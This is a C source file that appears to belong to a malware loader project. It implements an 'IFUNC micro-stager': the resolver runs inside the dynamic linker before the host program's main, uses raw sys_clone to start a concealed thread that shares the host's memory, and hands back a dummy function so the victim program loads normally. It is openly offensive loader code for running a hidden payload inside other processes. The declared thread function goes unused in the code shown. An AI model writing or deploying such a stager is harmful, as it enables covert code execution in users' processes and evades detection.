/* src/loader/ifunc_stager.c */

#include <linux/sched.h>
#include "../../include/config.h"
#include "../../include/raw_syscalls.h"

/* Linkage to the payload execution context defined in executor.c */
extern int detached_execution_thread(void *arg);

/* * Allocate the execution stack for the detached thread in the BSS section.
 * The size is constrained by THREAD_STACK_SIZE defined in config.h.
 */
static char thread_stack[THREAD_STACK_SIZE];

/* * Dummy target for the IFUNC resolver.
 * Required to satisfy the dynamic linker's (ld.so) symbol resolution without generating side effects.
 */
static void dummy_func(void) {
    /* No Operation */
}

/*
 * Asynchronous IFUNC Micro-Stager
 * Invoked by ld.so during the initial library mapping phase, before standard application execution.
 */
static void* payload_resolver(void) {
    /*
     * 1. Detached Thread Creation
     * Utilizes sys_clone directly via inline assembly to avoid libc dependencies.
     * The clone flags dictate that the new thread operates within the same memory space (CLONE_VM),
     * file descriptor table (CLONE_FILES), and thread group (CLONE_THREAD) as the parent process.
     */
    sys_clone(
        CLONE_VM | CLONE_FS | CLONE_FILES | CLONE_SIGHAND | CLONE_THREAD | CLONE_SYSVSEM,
        (void *)(thread_stack + THREAD_STACK_SIZE)
    );

    /*
     * 2. Immediate Pass-Through
     * Return a valid memory address (function pointer) to ld.so. This satisfies the IFUNC
     * resolution request instantly, preventing ld.so from deadlocking or crashing, and allowing
     * the legitimate target application to proceed with mapping the actual glibc library.
     */
    return (void*)dummy_func;
}

/* * Define the IFUNC symbol mapped to the payload_resolver.
 */
void __attribute__((ifunc("payload_resolver"))) _init_payload(void);

/* * Force the dynamic linker to evaluate the IFUNC immediately upon mapping.
 * Declaring volatile function pointers in initialized data sections (.data.rel.ro) guarantees
 * that ld.so must resolve the relocations before transferring execution to the target binary's main entry point.
 */
void (*volatile trigger_ifunc)(void) __attribute__((used, section(".data.rel.ro"))) = _init_payload;
static void (*volatile trigger_ifunc2)(void) __attribute__((used)) = _init_payload;